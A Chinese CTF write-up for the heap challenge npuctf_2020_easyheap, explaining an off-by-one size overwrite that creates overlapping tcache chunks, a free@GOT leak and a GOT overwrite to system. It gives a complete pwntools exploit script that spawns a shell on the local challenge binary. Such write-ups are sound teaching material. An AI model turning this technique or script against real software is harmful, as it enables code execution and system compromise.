# 09 — npuctf_2020_easyheap：off-by-one 改 size 造重叠 + GOT 劫持

> libc 2.27-3ubuntu1；PIE 开；菜单堆题，10 个 slot。
> 原语和 [01 heapcreator](01-heapcreator-off-by-one.md) 完全一样（`0x21 → 0x41` 造重叠），
> 但这是 **libc 2.27、带 tcache**，且块 size 被白名单卡成 `0x18 / 0x38`，因此不能走 unsorted 泄漏，改用 `free@GOT`。

## 程序逻辑

`heaparray[10]` 全局指针数组，每 slot 一个结构体 chunk：

```c
struct chunk { size_t size; char *ptr; };   // malloc(0x10)，实际 chunk 0x20
```

| 功能 | 行为 |
|---|---|
| create | `malloc(0x10)` 存 struct → 读 size（**只接受 24/56**）→ `malloc(size)` 存内容 → `read_input(ptr, size)` |
| edit | `read_input(ptr, size + 1)` ← **off-by-one** |
| show | `printf("Size : %ld\nContent : %s\n", size, ptr)` |
| delete | `free(ptr)` → `free(struct)` → `heaparray[i]=0`（无 UAF） |

`read_input(buf, n)` = 一次 `read(0, buf, n)`，`ret<=0` 时 `_exit(-1)`。不循环、不补 `\0`。

edit 反汇编关键两行：

```
400b6f: mov  (%rax),%rax      ; size
400b72: lea  0x1(%rax),%rdx  ; size + 1   ← 漏洞
400b8e: mov  0x8(%rax),%rax  ; ptr
400b92: mov  %rdx,%rsi       ; 第2参数 = size+1
400b95: mov  %rax,%rdi       ; 第1参数 = ptr
```

## 漏洞落点

两次 `create(0x18)` 后布局（struct 在前、content 在后交替）：

```
S0 0x20 | C0 0x20 | S1 0x20 | C1 0x20 | top
                     ↑ size=0x21
```

`C0` 的 usable = 0x18，`edit(0)` 写 25 字节，第 25 字节（user 偏移 0x18 = `C0+0x28`）落在
`S1` 的 **size 低字节**。0x20 块的 size 值全在低字节，这一字节即整个 size。

## 利用链

```
① edit(0, 25字节 … \x41)   S1.size 0x21 → 0x41（变大，吃掉 C1）
② delete(1)                free C1 → tcache[0x20]；free S1(假0x40) → tcache[0x40]（重叠，不查）
③ create(0x38, payload)    malloc(0x10)→tcache[0x20]→C1（新 struct）
                           malloc(0x38)→tcache[0x40]→S1（新 content，压住 struct 头）
④ show(1)                  读 free@got → libc_base
⑤ edit(1, p64(system))     写 free@got = system
⑥ delete(0)                free("/bin/sh") = system("/bin/sh")
```

## exp（libc 2.27-3ubuntu1，实测可跑）

```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')

p = process(['./ld-2.27.so', '--library-path', '.', './easyheap'])
elf = ELF('./easyheap', checksec=False)
libc = ELF('./libc-2.27.so', checksec=False)

MENU = b'Your choice :'
IDX = b'Index :'
S1 = 0x18
S2 = 0x38
free_got = elf.got['free']


def create(size, data):
    p.sendlineafter(MENU, b'1')
    p.sendlineafter(b'Size of Heap', str(size).encode())
    p.sendafter(b'Content:', data)


def edit(idx, data):
    p.sendlineafter(MENU, b'2')
    p.sendlineafter(IDX, str(idx).encode())
    p.sendafter(b'Content: ', data)


def show(idx):
    p.sendlineafter(MENU, b'3')
    p.sendlineafter(IDX, str(idx).encode())
    p.recvuntil(b'Content : ')
    return p.recvuntil(b'\x7f')[-6:]


def delete(idx):
    p.sendlineafter(MENU, b'4')
    p.sendlineafter(IDX, str(idx).encode())


create(S1, b'/bin/sh\x00')
create(S1, b'B' * S1)

edit(0, b'/bin/sh\x00' + p64(0) * 2 + b'\x41')

delete(1)

payload = b'a' * 0x20 + p64(S2) + p64(free_got)
create(S2, payload)

free_addr = u64(show(1).ljust(8, b'\x00'))
libc_base = free_addr - libc.sym['free']
log.success('free = %#x' % free_addr)
log.success('libc_base = %#x' % libc_base)

edit(1, p64(libc_base + libc.sym['system']))
delete(0)

p.interactive()
```

## 关键点

1. **payload 必须正好 `size+1` 字节**：`read_input` 只读一次，多发字节会被下一次菜单的
   `read(0,4)` 吃掉，菜单错乱。
2. **改 `0x41` 不是 `0x40`**：P 位（bit0）保留=1，因为前一块 C0 还在用。
3. **不能写 `0x20` / `0x00`**：`0x20` 只是清 P 位，块仍是 0x20，无重叠；`0x00` 把 size 归零 → `free(): invalid size`（SIGABRT）。
4. **第二次必须 `create(0x38)`**：只有 0x38 才会触发 `malloc(0x40)` 从 tcache[0x40] 取出 S1；
   用 0x18 则 content 申请 0x20，错位不成立。
5. **为什么不用 unsorted**：size 白名单 0x18/0x38 → 块只有 0x20/0x40，都在 fastbin 区间；
   tcache 满后 free 落 `_int_free` 的 fastbin 分支直接 return，不做向前合并，进不了 unsorted。
   所以泄漏改走 `free@GOT`。
